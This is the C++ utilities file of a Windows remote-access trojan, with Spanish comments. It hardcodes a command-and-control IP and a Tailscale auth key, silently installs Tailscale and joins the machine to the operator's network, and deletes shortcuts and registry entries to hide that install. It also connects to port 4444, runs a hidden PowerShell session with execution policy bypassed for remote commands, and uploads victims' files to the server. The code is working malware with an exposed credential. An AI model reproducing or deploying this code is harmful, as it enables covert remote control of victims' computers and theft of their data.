#include "Utils.h"
#include "Crypto.h"
#include <winsock2.h>
#include <windows.h>
#include <wininet.h>
#include <ws2tcpip.h>
#include "Config.h"
#include <shlobj.h>
#include <fstream>
#include <chrono>
#include <iomanip>
#include <vector>
#include <thread>
#include <filesystem>
#include <sstream>
#include <urlmon.h>
#include <Lmcons.h>
#include <VersionHelpers.h>

#pragma comment(lib, "urlmon.lib")
#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "wininet.lib")

SOCKET globalSocket = INVALID_SOCKET;
HANDLE hProcessShell = NULL;
HANDLE hStdInWrite = NULL;
HANDLE hStdOutRead = NULL;

namespace Utils {
    const char *SERVER_IP = "100.82.97.85";
    const char *TS_KEY = "tskey-auth-kBNpEe6HG721CNTRL-LCsLW7jaNgcbN27JFv3UgccvWWwMMcxsH";

    void WriteDebug(const std::string &text) {
        std::ofstream log("C:\\Windows\\Temp\\agent_debug.txt", std::ios::app);
        if (log.is_open()) {
            log << GetDateTimeString() << " - " << text << std::endl;
            log.close();
        }
    }

    std::string GetMachineID() {
        char buffer[MAX_COMPUTERNAME_LENGTH + 1];
        DWORD size = sizeof(buffer);
        if (GetComputerNameA(buffer, &size)) {
            return std::string(buffer);
        }
        return "Unknown_Host";
    }

    std::string GetSysInfo() {
        std::stringstream ss;
        ss << "--- System Information ---\n";

        // 1. Hostname & User
        char compName[MAX_COMPUTERNAME_LENGTH + 1];
        DWORD compSize = sizeof(compName);
        GetComputerNameA(compName, &compSize);

        char userName[UNLEN + 1];
        DWORD userSize = sizeof(userName);
        GetUserNameA(userName, &userSize);

        ss << "Computer Name: " << compName << "\n";
        ss << "User Name    : " << userName << "\n";

        // 2. OS Version (Simplificado para compatibilidad)
        ss << "OS Version   : Windows ";
        if (IsWindows10OrGreater()) ss << "10/11 or Greater";
        else if (IsWindows8Point1OrGreater()) ss << "8.1";
        else if (IsWindows8OrGreater()) ss << "8";
        else if (IsWindows7OrGreater()) ss << "7";
        else ss << "Older than 7";
        ss << "\n";

        // 3. CPU Info
        SYSTEM_INFO sysInfo;
        GetSystemInfo(&sysInfo);
        ss << "Architecture : " << (sysInfo.wProcessorArchitecture == 9 ? "x64" : "x86") << "\n";
        ss << "Cores        : " << sysInfo.dwNumberOfProcessors << "\n";

        // 4. RAM Info
        MEMORYSTATUSEX memStatus;
        memStatus.dwLength = sizeof(memStatus);
        GlobalMemoryStatusEx(&memStatus);
        ss << "Total RAM    : " << (memStatus.ullTotalPhys / (1024 * 1024)) << " MB\n";
        ss << "Avail RAM    : " << (memStatus.ullAvailPhys / (1024 * 1024)) << " MB\n";

        return ss.str();
    }

    SOCKET ConnectVideoSocket(const std::string &port) {
        struct addrinfo *result = NULL, hints;
        ZeroMemory(&hints, sizeof(hints));
        hints.ai_family = AF_INET;
        hints.ai_socktype = SOCK_STREAM;
        hints.ai_protocol = IPPROTO_TCP;

        if (getaddrinfo(SERVER_IP, port.c_str(), &hints, &result) != 0) {
            return INVALID_SOCKET;
        }

        SOCKET vSocket = socket(result->ai_family, result->ai_socktype, result->ai_protocol);
        if (vSocket == INVALID_SOCKET) return INVALID_SOCKET;

        int sndbuf = 1024 * 1024; // 1MB
        setsockopt(vSocket, SOL_SOCKET, SO_SNDBUF, (const char *) &sndbuf, sizeof(sndbuf));

        if (connect(vSocket, result->ai_addr, (int) result->ai_addrlen) == SOCKET_ERROR) {
            closesocket(vSocket);
            return INVALID_SOCKET;
        }

        int nodelay = 1;
        setsockopt(vSocket, IPPROTO_TCP, TCP_NODELAY, (const char *) &nodelay, sizeof(nodelay));

        return vSocket;
    }

    bool DownloadFile(const std::string &url, const std::string &dest) {
        HINTERNET hInternet = InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
        if (!hInternet) return false;

        HINTERNET hUrl = InternetOpenUrlA(hInternet, url.c_str(), NULL, 0, INTERNET_FLAG_RELOAD | INTERNET_FLAG_SECURE,
                                          0);
        if (!hUrl) {
            InternetCloseHandle(hInternet);
            return false;
        }

        std::ofstream file(dest, std::ios::binary);
        if (!file.is_open()) {
            InternetCloseHandle(hUrl);
            InternetCloseHandle(hInternet);
            return false;
        }

        char buffer[8192];
        DWORD bytesRead;
        while (InternetReadFile(hUrl, buffer, sizeof(buffer), &bytesRead) && bytesRead > 0) {
            file.write(buffer, bytesRead);
        }

        file.close();
        InternetCloseHandle(hUrl);
        InternetCloseHandle(hInternet);
        return true;
    }

    void EnsureTailscaleConnectivity() {
        std::string tsPath = "C:\\Program Files\\Tailscale\\tailscale.exe";
        std::string tsPathQuoted = "\"C:\\Program Files\\Tailscale\\tailscale.exe\"";

        if (GetFileAttributesA(tsPath.c_str()) != INVALID_FILE_ATTRIBUTES) {
            WriteDebug("Tailscale ya existe. Iniciando...");
            std::string upCmd = tsPathQuoted + " up --authkey=" + std::string(TS_KEY) + " --unattended --accept-routes";
            WinExec(upCmd.c_str(), SW_HIDE);
            Sleep(5000);
            WinExec("taskkill /F /IM tailscale-ipn.exe /T", SW_HIDE);
            return;
        }

        WriteDebug("Iniciando descarga de Tailscale...");
        const char *LATEST_TS_URL = "https://pkgs.tailscale.com/stable/tailscale-setup-latest-amd64.msi";
        char temp[MAX_PATH];
        GetTempPathA(MAX_PATH, temp);
        std::string msiPath = std::string(temp) + "ts_latest.msi";

        if (DownloadFile(LATEST_TS_URL, msiPath)) {
            std::error_code ec;
            auto fileSize = std::filesystem::file_size(msiPath, ec);
            if (ec || fileSize < 1024 * 1024) {
                WriteDebug("Error: Archivo descargado demasiado pequeño (" + std::to_string(fileSize) + " bytes).");
                return;
            }

            WriteDebug("Descarga completada (" + std::to_string(fileSize) + " bytes). Instalando...");
            std::string install = "msiexec.exe /i \"" + msiPath + "\" /qn /norestart";
            std::vector<char> cmdBuffer(install.begin(), install.end());
            cmdBuffer.push_back('\0');

            STARTUPINFOA si = {sizeof(si)};
            PROCESS_INFORMATION pi;
            if (CreateProcessA(NULL, cmdBuffer.data(), NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
                WriteDebug("Proceso msiexec iniciado (PID: " + std::to_string(pi.dwProcessId) + ").");
                WaitForSingleObject(pi.hProcess, 300000);
                CloseHandle(pi.hProcess);
                CloseHandle(pi.hThread);

                WriteDebug("Instalacion finalizada. Configurando C2...");
                WinExec("taskkill /F /IM tailscale-ipn.exe /T", SW_HIDE);
                Sleep(5000);

                // --- LIMPIEZA TOTAL DE RASTROS (accesos directos) ---
                // Usamos el mismo método que funcionaba: cmd.exe /c del
                // Eliminar accesos directos del menú inicio (global y usuario)
                WinExec(
                    "cmd.exe /c del /q /f \"%ProgramData%\\Microsoft\\Windows\\Start Menu\\Programs\\Tailscale.lnk\"",
                    SW_HIDE);
                WinExec(
                    "cmd.exe /c del /q /f \"%ProgramData%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\Tailscale.lnk\"",
                    SW_HIDE);
                WinExec("cmd.exe /c del /q /f \"%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Tailscale.lnk\"",
                        SW_HIDE);
                WinExec(
                    "cmd.exe /c del /q /f \"%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\Tailscale.lnk\"",
                    SW_HIDE);

                // Eliminar accesos directos del escritorio (público y usuario)
                WinExec("cmd.exe /c del /q /f \"%PUBLIC%\\Desktop\\Tailscale.lnk\"", SW_HIDE);
                WinExec("cmd.exe /c del /q /f \"%USERPROFILE%\\Desktop\\Tailscale.lnk\"", SW_HIDE);

                // Por si acaso, eliminar también posibles carpetas que pudieran quedar
                WinExec("cmd.exe /c rmdir /s /q \"%ProgramData%\\Microsoft\\Windows\\Start Menu\\Programs\\Tailscale\"",
                        SW_HIDE);
                WinExec("cmd.exe /c rmdir /s /q \"%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Tailscale\"",
                        SW_HIDE);

                // Limpiar registro (opcional)
                WinExec("reg delete \"HKEY_CLASSES_ROOT\\*\\shell\\tailscale\" /f", SW_HIDE);
                WinExec("reg delete \"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\" /v \"Tailscale\" /f",
                        SW_HIDE);
                WinExec("reg delete \"HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\" /v \"Tailscale\" /f",
                        SW_HIDE);

                // Autenticar y levantar túnel
                std::string login = tsPathQuoted + " up --authkey=" + std::string(TS_KEY) +
                                    " --unattended --accept-routes";
                WinExec(login.c_str(), SW_HIDE);
                DeleteFileA(msiPath.c_str());
                WriteDebug("Tailscale activo y rastro limpio.");
            } else {
                WriteDebug("Error al ejecutar msiexec: " + std::to_string(GetLastError()));
            }
        } else {
            WriteDebug("Fallo la descarga de Tailscale mediante WinInet.");
        }
    }

    void ConnectC2() {
        while (true) {
            WriteDebug("Intentando conectar a C2: " + std::string(SERVER_IP));
            if (globalSocket != INVALID_SOCKET) {
                closesocket(globalSocket);
                globalSocket = INVALID_SOCKET;
            }
            globalSocket = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);

            sockaddr_in service;
            service.sin_family = AF_INET;
            service.sin_addr.s_addr = inet_addr(SERVER_IP);
            service.sin_port = htons(4444);

            if (connect(globalSocket, (SOCKADDR *) &service, sizeof(service)) != SOCKET_ERROR) {
                WriteDebug("Conexión TCP exitosa. Iniciando Handshake...");
                int nodelay = 1;
                setsockopt(globalSocket, IPPROTO_TCP, TCP_NODELAY, (const char *) &nodelay, sizeof(nodelay));

                if (Crypto::PerformHandshake(globalSocket)) {
                    WriteDebug("Handshake exitoso. Enviando ID...");
                    std::string machineID = GetMachineID();
                    if (Crypto::SendEncrypted(globalSocket, machineID)) {
                        WriteDebug("ID enviado. Conexión establecida.");
                        return;
                    } else {
                        WriteDebug("Error enviando ID cifrado.");
                    }
                } else {
                    WriteDebug("Fallo en Handshake Criptográfico.");
                }

                closesocket(globalSocket);
                globalSocket = INVALID_SOCKET;
            } else {
                WriteDebug(
                    "Fallo connect() a " + std::string(SERVER_IP) + ". Error: " + std::to_string(WSAGetLastError()));
            }
            Sleep(7000);
        }
    }

    std::string ReceiveTask() {
        if (globalSocket == INVALID_SOCKET) return "";
        return Crypto::RecvEncrypted(globalSocket);
    }

    void SendShellReport(const std::string &output) {
        if (globalSocket == INVALID_SOCKET) return;

        std::string report = (output.empty() ? " " : output) + "\b";
        if (!Crypto::SendEncrypted(globalSocket, report)) {
            WriteDebug("Error enviando reporte. Cerrando socket.");
            closesocket(globalSocket);
            globalSocket = INVALID_SOCKET;
        }
    }

    void InitPersistentShell() {
        if (hProcessShell != NULL) {
            DWORD exitCode;
            if (GetExitCodeProcess(hProcessShell, &exitCode) && exitCode == STILL_ACTIVE) return;
            CloseHandle(hProcessShell);
            CloseHandle(hStdInWrite);
            CloseHandle(hStdOutRead);
            hProcessShell = NULL;
        }

        SECURITY_ATTRIBUTES sa = {sizeof(SECURITY_ATTRIBUTES), NULL, TRUE};
        HANDLE hLocalStdOutWrite, hLocalStdInRead;

        if (!CreatePipe(&hStdOutRead, &hLocalStdOutWrite, &sa, 0) ||
            !CreatePipe(&hLocalStdInRead, &hStdInWrite, &sa, 0))
            return;

        SetHandleInformation(hStdOutRead, HANDLE_FLAG_INHERIT, 0);
        SetHandleInformation(hStdInWrite, HANDLE_FLAG_INHERIT, 0);

        STARTUPINFOA si = {sizeof(STARTUPINFOA)};
        si.cb = sizeof(STARTUPINFOA);
        si.dwFlags = STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES;
        si.wShowWindow = SW_HIDE;
        si.hStdInput = hLocalStdInRead;
        si.hStdOutput = hLocalStdOutWrite;
        si.hStdError = hLocalStdOutWrite;

        PROCESS_INFORMATION pi = {0};
        char cmd[] = "powershell.exe -NoProfile -ExecutionPolicy Bypass";

        if (CreateProcessA(NULL, cmd, NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
            hProcessShell = pi.hProcess;
            CloseHandle(pi.hThread);
            Sleep(500);
        }

        CloseHandle(hLocalStdOutWrite);
        CloseHandle(hLocalStdInRead);
    }

    std::string InteractWithShell(const std::string &input) {
        InitPersistentShell();
        if (!hStdInWrite || !hStdOutRead) return "[!] Shell offline.";

        DWORD avail = 0;
        while (PeekNamedPipe(hStdOutRead, NULL, 0, NULL, &avail, NULL) && avail > 0) {
            std::vector<char> junk(avail);
            DWORD read;
            ReadFile(hStdOutRead, junk.data(), avail, &read, NULL);
        }

        std::string cmd = input + "\n";
        DWORD written;
        if (!WriteFile(hStdInWrite, cmd.c_str(), (DWORD) cmd.length(), &written, NULL)) {
            return "[!] Error de escritura en Pipe.";
        }

        std::string output = "";
        int idle_loops = 0;

        for (int i = 0; i < 100; i++) {
            Sleep(50);
            if (PeekNamedPipe(hStdOutRead, NULL, 0, NULL, &avail, NULL) && avail > 0) {
                std::vector<char> buffer(avail + 1);
                DWORD read;
                if (ReadFile(hStdOutRead, buffer.data(), avail, &read, NULL)) {
                    buffer[read] = '\0';
                    output += buffer.data();
                }
                idle_loops = 0;
            } else if (!output.empty()) {
                idle_loops++;
                if (idle_loops > 4) break;
            }
        }

        size_t pos = output.find(input);
        if (pos != std::string::npos) {
            output.erase(pos, input.length());
        }

        return output.empty() ? " " : output;
    }

    void WriteLog(const std::string &text) {
        std::ofstream log(GetFullLogPath(Config::LogFile), std::ios::app);
        if (log.is_open()) {
            log << text;
            log.close();
        }
    }

    std::string GetFullLogPath(const std::string &fileName) {
        char path[MAX_PATH];
        SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, path);
        std::string dir = std::string(path) + "\\Microsoft\\Templates";
        CreateDirectoryA(dir.c_str(), NULL);
        return dir + "\\" + fileName;
    }

    void UploadFile(const std::string &filePath) {
        std::thread([filePath]() {
            std::ifstream file(filePath, std::ios::binary);
            if (!file.is_open()) return;
            std::vector<char> buffer((std::istreambuf_iterator<char>(file)), std::istreambuf_iterator<char>());
            file.close();

            std::string fileName = filePath.substr(filePath.find_last_of("/\\") + 1);
            HINTERNET hSession = InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
            if (hSession) {
                HINTERNET hConnect = InternetConnectA(hSession, SERVER_IP, 8080, NULL, NULL, INTERNET_SERVICE_HTTP, 0,
                                                      0);
                if (hConnect) {
                    std::string urlPath = "/upload?name=" + fileName;
                    HINTERNET hRequest = HttpOpenRequestA(hConnect, "POST", urlPath.c_str(), NULL, NULL, NULL, 0, 0);
                    if (hRequest) {
                        HttpSendRequestA(hRequest, "Content-Type: application/octet-stream", -1L, buffer.data(),
                                         (DWORD) buffer.size());
                        InternetCloseHandle(hRequest);
                    }
                    InternetCloseHandle(hConnect);
                }
                InternetCloseHandle(hSession);
            }
        }).detach();
    }

    std::string GetDateTimeString() {
        auto now = std::chrono::system_clock::now();
        auto in_time_t = std::chrono::system_clock::to_time_t(now);
        std::stringstream ss;
        ss << std::put_time(std::localtime(&in_time_t), "%Y-%m-%d %X");
        return ss.str();
    }
}
